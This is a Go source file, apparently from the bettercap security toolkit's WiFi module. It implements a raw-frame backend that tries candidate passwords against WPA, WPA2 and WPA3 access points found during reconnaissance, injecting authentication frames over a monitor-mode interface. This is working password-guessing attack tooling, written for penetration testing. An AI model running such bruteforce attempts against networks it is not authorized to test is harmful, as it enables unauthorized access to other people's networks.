package wifi

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"net"
	"sync"
	"syscall"
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// wpaVendorOUI is the OUI + type prefix of the WPA vendor information element.
var wpaVendorOUI = []byte{0x00, 0x50, 0xf2, 0x01}

// rawTarget is a bruteforce target resolved to everything a raw 802.11
// authentication attempt needs.
type rawTarget struct {
	name    string
	target  *wpa.Target
	channel int
}

// rawTransport implements wpa.Transport on the module monitor-mode handle.
type rawTransport struct {
	mod *WiFiModule
	rx  chan gopacket.Packet
	mu  sync.Mutex
}

func (t *rawTransport) Send(frame []byte) error {
	// libpcap handles are not goroutine safe: the rogue AP sends from
	// several goroutines (beacons, responders, bridge), serialize them
	t.mu.Lock()
	defer t.mu.Unlock()

	var err error
	// retry on EAGAIN up to a ~1.2s budget: slow radios stall the TX queue for
	// hundreds of milliseconds while the phy reconfigures (channel joins),
	// and critical frames (auth/assoc/EAPOL) must survive that
	deadline := time.Now().Add(1200 * time.Millisecond)
	for {
		if err = t.mod.handle.WritePacketData(frame); err == nil {
			t.mod.Session.Queue.TrackSent(uint64(len(frame)))
			return nil
		} else if !errors.Is(err, syscall.EAGAIN) || time.Now().After(deadline) {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	return fmt.Errorf("could not inject WiFi packet: %w", err)
}

// SendBestEffort transmits a disposable frame (beacon, probe response): a
// single attempt, so periodic frames never stall critical ones behind EAGAIN
// retries.
func (t *rawTransport) SendBestEffort(frame []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()

	if err := t.mod.handle.WritePacketData(frame); err != nil {
		return fmt.Errorf("could not inject WiFi packet: %w", err)
	}
	t.mod.Session.Queue.TrackSent(uint64(len(frame)))
	return nil
}

func (t *rawTransport) Frames() <-chan gopacket.Packet { return t.rx }

// serializeIE re-serializes a decoded information element to its raw bytes.
func serializeIE(ie *layers.Dot11InformationElement) []byte {
	raw := []byte{byte(ie.ID), byte(len(ie.OUI) + len(ie.Info))}
	raw = append(raw, ie.OUI...)
	raw = append(raw, ie.Info...)
	return raw
}

// resolveRawTarget resolves an ESSID or BSSID to a rawTarget using the access
// points collected during reconnaissance.
func (mod *WiFiModule) resolveRawTarget(name string) (*rawTarget, error) {
	var ap *network.AccessPoint
	if mac, err := net.ParseMAC(name); err == nil {
		if found, ok := mod.Session.WiFi.Get(mac.String()); ok {
			ap = found
		}
	} else {
		mod.Session.WiFi.EachAccessPoint(func(_ string, a *network.AccessPoint) {
			if ap == nil && a.ESSID() == name {
				ap = a
			}
		})
	}
	if ap == nil {
		return nil, fmt.Errorf("%q is not a known access point, run wifi.recon first", name)
	}

	snapshot := ap.Snapshot()

	// extract the security information element from the AP beacon
	beacon := ap.Handshake().Beacon()
	if beacon == nil {
		return nil, fmt.Errorf("no beacon captured for %s, run wifi.recon on channel %d first", name, snapshot.Channel)
	}

	var rsnIE, wpaIE []byte
	for _, layer := range beacon.Layers() {
		ie, ok := layer.(*layers.Dot11InformationElement)
		if !ok {
			continue
		}
		switch {
		case ie.ID == layers.Dot11InformationElementIDRSNInfo:
			rsnIE = serializeIE(ie)
		case ie.ID == layers.Dot11InformationElementIDVendor && bytes.Equal(ie.OUI, wpaVendorOUI):
			wpaIE = serializeIE(ie)
		}
	}

	target := &wpa.Target{
		BSSID: snapshot.HW,
		ESSID: snapshot.Hostname,
	}

	// pairwiseCipher picks CCMP when offered, otherwise the first suite
	pairwiseCipher := func(suites []packets.CipherSuite) byte {
		cipher := byte(suites[0].Type)
		for _, s := range suites {
			if s.Type == packets.Dot11CipherType(wpa.CipherCCMP) {
				cipher = wpa.CipherCCMP
			}
		}
		return cipher
	}

	switch {
	case rsnIE != nil:
		rsn, err := packets.Dot11InformationElementRSNInfoDecode(rsnIE[2:])
		if err != nil {
			return nil, fmt.Errorf("could not parse RSN IE of %s: %v", name, err)
		}
		if rsn.Pairwise.Count == 0 {
			return nil, fmt.Errorf("%s advertises no pairwise ciphers", name)
		}
		hasPSK, hasSAE := false, false
		for i := uint16(0); i < rsn.AuthKey.Count; i++ {
			switch rsn.AuthKey.Suites[i].Type {
			case wpa.AKMPSK:
				hasPSK = true
			case wpa.AKMSAE:
				hasSAE = true
			}
		}
		// build our own IE advertising a single AKM instead of mirroring the
		// AP's one, so the AP can't negotiate something we don't support
		// (e.g. PSK/SHA-256)
		pairwise := pairwiseCipher(rsn.Pairwise.Suites)
		group := byte(rsn.Group.Type)
		// in WPA2/WPA3 transition mode prefer the simpler PSK path
		if hasPSK {
			target.Security = wpa.SecurityWPA2
			target.SecurityIE = wpa.BuildRSNIE(group, pairwise, wpa.AKMPSK, false)
		} else if hasSAE {
			target.Security = wpa.SecurityWPA3
			target.SecurityIE = wpa.BuildRSNIE(group, pairwise, wpa.AKMSAE, true)
		} else {
			return nil, fmt.Errorf("%s uses an unsupported key management suite", name)
		}
	case wpaIE != nil:
		vendor, err := packets.Dot11InformationElementVendorInfoDecode(wpaIE[2+4:])
		if err != nil || vendor.Unicast.Count == 0 {
			return nil, fmt.Errorf("could not parse WPA IE of %s", name)
		}
		target.Security = wpa.SecurityWPA
		target.SecurityIE = wpa.BuildWPAIE(byte(vendor.Multicast.Type), pairwiseCipher(vendor.Unicast.Suites))
	case snapshot.Encryption == "WEP":
		target.Security = wpa.SecurityWEP
	default:
		return nil, fmt.Errorf("%s is an open network", name)
	}

	return &rawTarget{
		name:    name,
		target:  target,
		channel: snapshot.Channel,
	}, nil
}

// setupRawBruteforce resolves all configured targets for the raw backend.
func (mod *WiFiModule) setupRawBruteforce() error {
	if err, source := mod.StringParam("wifi.source.file"); err != nil {
		return err
	} else if source != "" {
		return errors.New("the raw bruteforce backend can not be used with wifi.source.file")
	}

	// a single half-duplex radio can only run one attempt at a time
	if mod.bruteforce.workers != 1 {
		mod.Warning("forcing wifi.bruteforce.workers=1 for the raw backend")
		mod.bruteforce.workers = 1
	}

	mod.bruteforce.rawTargets = make([]*rawTarget, 0, len(mod.bruteforce.targets))
	for _, name := range mod.bruteforce.targets {
		target, err := mod.resolveRawTarget(name)
		if err != nil {
			return err
		}
		mod.Debug("target %s: %s %s on channel %d", name, target.target.BSSID, target.target.Security, target.channel)
		mod.bruteforce.rawTargets = append(mod.bruteforce.rawTargets, target)
	}
	return nil
}

// startRawReader starts the goroutine feeding frames from the monitor handle
// to the raw frame channel, while running() is true. The rx channel is closed
// when the reader exits, unblocking any pending consumer.
func (mod *WiFiModule) startRawReader(running func() bool) {
	mod.startRawReaderTo(mod.rawRx, running)
}

// startRawReaderTo feeds frames from the monitor handle to rx, closing rx
// when the reader exits. It is shared by the raw bruteforce backend and the
// WPS client.
func (mod *WiFiModule) startRawReaderTo(rx chan gopacket.Packet, running func() bool) {
	mod.reads.Add(1)
	go func() {
		defer mod.reads.Done()
		defer close(rx)

		src := gopacket.NewPacketSource(mod.handle, mod.handle.LinkType())
		for packet := range src.Packets() {
			if packet == nil {
				continue
			} else if !running() {
				return
			}
			// block until the consumer catches up instead of silently
			// dropping frames: a full 256-slot channel used to eat EAPOL
			// and DHCP exchanges under beacon load, for good
			for {
				select {
				case rx <- packet:
					goto sent
				case <-time.After(50 * time.Millisecond):
					if !running() {
						return
					}
				}
			}
		sent:
		}
	}()
}

// stopRawBruteforce releases the monitor handle used by the raw backend.
func (mod *WiFiModule) stopRawBruteforce() {
	// nothing to tear down if the raw backend was never set up (e.g. this is
	// a plain recon stop); the transport is the marker that it was.
	if mod.rawTransport == nil {
		return
	}
	mod.bruteforce.rawOnce.Do(func() {
		ifName := mod.iface.Name()
		if mod.ibssShadow {
			mod.teardownIBSSShadow()
			mod.ibssShadow = false
		}
		if mod.activeMon {
			mod.teardownActiveMonitor()
			mod.activeMon = false
		}
		// hand the interface back to NetworkManager so it reconnects instead
		// of being left down/unmanaged (and, for IBSS, with the restored MAC).
		mod.remanageNetworkManager(ifName)
		if mod.handle != nil {
			mod.handle.Close()
			mod.handle = nil
		}
		mod.rawTransport = nil
	})
}

// wifiBruteforceRaw performs one password attempt with pure Go raw 802.11
// frames over the monitor interface.
func wifiBruteforceRaw(mod *WiFiModule, job bruteforceJob) (bool, error) {
	if job.raw == nil {
		return false, fmt.Errorf("no raw target for %s", job.essid)
	}

	// move the IBSS shadow to the target channel so the AP's frames get
	// acknowledged by the hardware
	if mod.ibssShadow {
		if err := mod.joinIBSSShadow(job.raw.channel, nil); err != nil {
			mod.Warning("could not join the IBSS shadow on channel %d: %v", job.raw.channel, err)
		}
	}

	if network.GetInterfaceLiveChannel(mod.iface.Name()) != job.raw.channel {
		if err := network.SetInterfaceChannel(mod.iface.Name(), job.raw.channel); err != nil {
			return false, fmt.Errorf("could not hop to channel %d: %v", job.raw.channel, err)
		}
	}

	client := &wpa.Client{
		STA: mod.iface.HW,
		Tx:  mod.rawTransport,
		Log: mod.Debug,
	}
	authenticated, err := client.Attempt(context.Background(), job.raw.target, job.password, job.timeout)
	if err != nil {
		return false, err
	}

	// repeatedly associating but never getting an M1 means the AP is dropping
	// us because our frames are not acknowledged at the PHY level
	if authenticated || client.LastStage != "assoc" {
		mod.noM1Streak = 0
	} else {
		mod.noM1Streak++
		if mod.noM1Streak == 3 {
			mod.Warning("associating to %s works but no handshake frames are received: the AP is likely dropping us because our frames are not ACKed at the PHY level - try the wpa_supplicant backend", job.raw.target.BSSID)
		}
	}

	return authenticated, nil
}
